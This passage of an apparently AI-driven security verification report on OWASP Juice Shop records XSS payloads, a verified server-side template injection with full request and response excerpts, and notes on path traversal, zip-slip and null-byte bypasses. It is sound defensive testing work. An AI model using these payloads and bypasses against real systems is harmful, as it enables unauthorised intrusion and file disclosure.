{"status":"success","data":{"id":10,"comment":"","rating":5,"updatedAt":"2026-12-22T13:33:22.713Z","createdAt":"2026-12-22T13:33:22.713Z","UserId":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 4 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: the browser did not complete an unblocked execution attempt
verdict not accepted: the browser did not complete an unblocked execution attempt
```

</details>

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-004-df6ba5dbd0f32a1f-poc.har`, `evidence/T-004-df6ba5dbd0f32a1f-angular-sanitizer-bypass-xss-http-1.png` · [test details](#details-t-004)

<a id="t-076"></a>
#### 🟨 T-076 · XSS from order ID in track-result rendered — track-result.component.ts:49

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:38 UTC | [F-076](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-076) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **8** | `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` | anonymous | 200, 72 bytes |
| 9 | `browser GET /#/track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3ae57ed6'.concat('afa54…` | anonymous | 200, 9984 bytes, marker not executed, 28 requests |
| 10 | `browser GET /#/track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3ae57ed6'.concat('afa54…` | anonymous | 200, 9984 bytes, marker not executed, 28 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-076-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 8** (without the XSS payload) · `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` as anonymous → 200, 72 bytes

```http
GET /rest/track-order/<img src=x onerror=alert(1)> HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"<img src=x onerror=alert(1)>"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: the browser did not complete an unblocked execution attempt
```

</details>

Cross-run key `frontend/src/app/track-result/track-result.component.ts|CWE-79` · files: `evidence/T-076-poc.har`, `evidence/T-076-xss-from-order-id-in-track-result-rendered-http-1.png` · [test details](#details-t-076)

<a id="t-077"></a>
#### 🟨 T-077 · Product description stored without sanitization — models/product.ts:61

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:40 UTC | [F-077](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-077) |

**Why not confirmed:** Agent's assessment: Source confirms the vulnerable path (models/product.ts:61, restfulXssChallenge flag) and the POST /api/Products route (server.ts:399) exists, but every attempt to actually create the product with the marker payload was refused by the test ….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the vulnerable path (models/product.ts:61, restfulXssChallenge flag) and the POST /api/Products route (server.ts:399) exists, but every attempt to actually create the product with the marker payload was ….

Cross-run key `models/product.ts|CWE-79` · [test details](#details-t-077)

<a id="t-129"></a>
#### 🟨 T-129 · Server data written with document.write in data — data-export.component.ts:72

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟢 Low, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:42 UTC | [F-129](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-129) |

**Why not confirmed:** Agent's assessment: The sink at data-export.component.ts:72 calls document.write(this.userData) with no sanitization, confirming the vulnerable pattern exists in source.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The sink at data-export.component.ts:72 calls document.write(this.userData) with no sanitization, confirming the vulnerable pattern exists in source.

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · [test details](#details-t-129)

### Template injection

<a id="t-041"></a>
#### 🟥 T-041 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-22 13:45 UTC | [F-041](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 42, 52: 302; baseline input, read with /profile, steps 43, 53: 200; true condition, steps 44, 48, 54, 58: 302, the same answer; true condition, read with /profile, steps 45, 49, 55, 59: its result returned; false condition, steps 46, 50, 56, 60: 302, the same answer; false condition, read with /profile, steps 47, 51, 57, 61: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5136 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5134 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5136 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5134 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5139 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5137 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 500, 1044 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 38 more in the HAR file | | |

##### Exploit in the application

![Application screenshot evidence/T-041-input-compiled-as-template-source.png](evidence/T-041-input-compiled-as-template-source.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 45. View as account-1.
```


##### Evidence images

![Evidence image evidence/T-041-input-compiled-as-template-source-http-1.png](evidence/T-041-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-041-input-compiled-as-template-source-http-2.png](evidence/T-041-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 43, which is not an exact quote from its recorded answer; the excerpt of step 44, which is not an exact quote from its recorded answer; the excerpt of step 46, which is not an exact quote from its recorded answer. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61.

```text
Test agent's account: An authenticated user set their username field to a marker-prefixed JavaScript expression (#{6250*4158}); the server evaluated it server-side and returned the computed product (25987500) embedded in the profile page, while a different expression (6250+4158) produced the correctly different sum (10408). This proves arbitrary expression evaluation on attacker-controlled input.
```

**Normal request · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline username set to plain marker value
```

```http
POST /profile HTTP/1.1

{"username":"vrfcf79fa1b_plainuser"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 43** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Baseline profile shows plain username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to marker + #{6250*4158} expression
⟦vrfcf79fa1b#{6250*4158}⟧: injected expression carrying finding marker
```

```http
POST /profile HTTP/1.1

{"username":"⟦vrfcf79fa1b#{6250*4158}⟧"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 45** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page shows evaluated product 25987500
Verifier's observation: its result returned
⟦\vrfcf79fa1b25987500⟧: server-computed product reflected in page
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦\vrfcf79fa1b25987500⟧</p>
```

**Control · step 46** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to marker + #{6250+4158} (different expression)
```

```http
POST /profile HTTP/1.1

{"username":"vrfcf79fa1b#{6250+4158}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 47** · `GET /profile` as account-1 → 200, 5129 bytes

```text
Test agent: Profile page shows evaluated sum 10408, distinct from product
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b10408</p>
```

**Normal request · step 52** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b_plainuser⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 53** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 48** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250*4159⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 49** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦25993750⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 50** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250+4159⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 51** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦10409⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 54** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250*4158⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦25987500⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 56** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250+4158⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦10408⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 58** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250*4159⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦25993750⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 60** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfcf79fa1b#{6250+4159⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 61** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5132 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfcf79fa1b⟦10409⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5132 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5129 B

the agent said: "Username field is eval'd server-side when matching #{...}; setting username to vrfcf79fa1b#{expr} should execute arithmetic and reflect the computed result in the profile page, with the marker preserved outside the evaluated expression."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-041-exchanges.json`, `evidence/T-041-input-compiled-as-template-source.png`, `evidence/T-041-poc.har`, `evidence/T-041-input-compiled-as-template-source-http-1.png`, `evidence/T-041-input-compiled-as-template-source-http-2.png` · [test details](#details-t-041)

### Open redirect

<a id="t-072"></a>
#### 🟨 T-072 · Redirect allowlist uses substring match — lib/insecurity.ts:136

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-601 · open redirect | clear | 2026-12-22 13:47 UTC | [F-072](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-072) |

**Why not confirmed:** Agent's assessment: The finding's evidence (lib/insecurity.ts:136) defines isRedirectAllowed with substring matching, and routes/redirect.ts consumes it, but this route is not among the finding's named handlers (POST /rest/memories, GET /api/Users, POST /api/….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding's evidence (lib/insecurity.ts:136) defines isRedirectAllowed with substring matching, and routes/redirect.ts consumes it, but this route is not among the finding's named handlers (POST /rest/memories, GET /a….

Cross-run key `lib/insecurity.ts|CWE-601` · [test details](#details-t-072)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-033"></a>
<details>
<summary>T-033: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
POST /dataerasure accepts a layout parameter that is passed through path.resolve and a weak substring deny-list before being used in res.render, allowing arbitrary local file read. Step 6 used a relative traversal path '../verifier-marker.txt' as the layout value while authenticated as account-1; the server returned HTTP 200 with body '[marker-file]......', confirming the operator-placed marker file at /juice-shop/verifier-marker.txt was read and rendered, with no dot segments in the URL path itself (traversal was in the body parameter).
```

**Other observations** (not verified)

```text
The deny-list only blocks substrings 'ftp','ctf.key','encryptionkeys', not actual path traversal, confirming the described weak filter.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-request-controlled-template-layout-path-in-data-erasure-http-1.png`, `evidence/T-033-request-controlled-template-layout-path-in-data-erasure-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- T-033: The composed HTTP proof panel shows only response headers (e.g., 'HTTP/1.1 200 OK / content-type: text/html; charset=utf-8') for both the control and attack steps, but never displays the actual marker-file body ('[marker-file]......') that…
- T-033: The control step (step 3) used payload '../../../../verifier-marker.txt' while the attack step (step 6) used a different payload '../verifier-marker.txt'.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The vulnerable extraction code (routes/fileUpload.ts:30-34) only executes when challenges.fileWriteChallenge is enabled (gated by utils.isChallengeEnabled). Step 7 queried the challenge status but returned an empty data array, so the runtime enablement state of fileWriteChallenge could not be confirmed. Additionally, exploiting this finding requires posting a real multipart/form-data request with a binary zip file part containing a crafted entry path; the available http_request tool only supports JSON or form-urlencoded bodies, not multipart file uploads, so a genuine zip upload with a traversal entry cannot be constructed with the tools available. Without confirming the prerequisite challenge is active and without the capability to send a real zip file upload, this finding cannot be proven or disproven at runtime.
```

**Other observations** (not verified)

```text
Source confirms the containment check at fileUpload.ts:33 uses includes() on a resolved path, which is ineffective against traversal paths, matching the finding's described weakness.
Extraction only runs when challenges.fileWriteChallenge is enabled; runtime enablement could not be confirmed via /api/Challenges?name= query which returned an empty result.
No tool capability exists to send a real multipart/form-data file upload (zip binary with crafted entry name), preventing construction of the proof request.
Prerequisite read: GET /api/Challenges?name=fileWriteChallenge, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite The fileWriteChallenge name query returned empty data array, indicating the challenge name parameter did not match or status unknown; need to confirm whether extraction code path (gated by isChallengeEnabled) is actually active in this running instance: observed (recorded steps [7]).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). A POST to /file-upload with a form string field named 'file' (not a real binary file part) returned 400 'File is not passed', showing multer requires an actual multipart file field, but this does not establish that the toolset's available actions (including untried derive_request) cannot build one.
QA interpretation from review 1. Step 1 (open). Source confirms extraction into uploads/complaints/+fileName with weak includes() check, but whether this path actually executes depends on challenges.fileWriteChallenge being enabled at runtime, which remains unchecked.
QA interpretation from review 2. Step 7 (open). Query for fileWriteChallenge status returned an empty data array, so runtime enablement of the vulnerable code path remains unconfirmed.
QA interpretation from review 2. Step 8 (observed). check_prerequisite was invoked but only recorded the inconclusive empty-data observation; it did not establish whether fileWriteChallenge is active.
QA interpretation from review 2. Step 3 (observed). A form POST without a binary file part was rejected with 'File is not passed', confirming the tool could not supply a real multipart zip file to exercise the sink.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-097"></a>
<details>
<summary>T-097: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The exploit requires an actual null byte (0x00) within the :file path segment, which must appear as a literal %00 in the URL since Express decodes it exactly once via decodeURIComponent. Two attempts to send this (percent-encoded %00 and a raw \x00 character) were both refused by the http_request tool itself as 'out of scope: ambiguous (encoded separator)' or 'unparseable URL', before any request reached the target. No alternative encoding exists that would produce a genuine null byte server-side without being caught by the same refusal rule: double-encoding (%2500) would only decode to a literal '%00' string, not an actual null byte, and would not trigger the cutOffPoisonNullByte bypass described in the source (routes/fileServer.ts lines 26-32). Source review confirms the vulnerable logic exists (extension check before null-byte truncation), but this is a static code finding, not a request outcome. Because the test harness itself blocks the only valid encoding needed to exercise this path, the finding cannot be proven or disproven at runtime within the available tooling.
```

**Other observations** (not verified)

```text
routes/fileServer.ts confirms endsWithAllowlistedFileType() runs before security.cutOffPoisonNullByte(), consistent with the described poison-null-byte bypass mechanism (static evidence only).
Both attempts to send a null byte in the /ftp/:file path (steps 1 and 2) were refused by the http_request tool as out-of-scope before reaching the target, not as a server-side rejection.
No in-scope encoding of a literal null byte is available through the provided tooling; double percent-encoding (%2500) would not reproduce the required null byte and was judged not a valid test.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
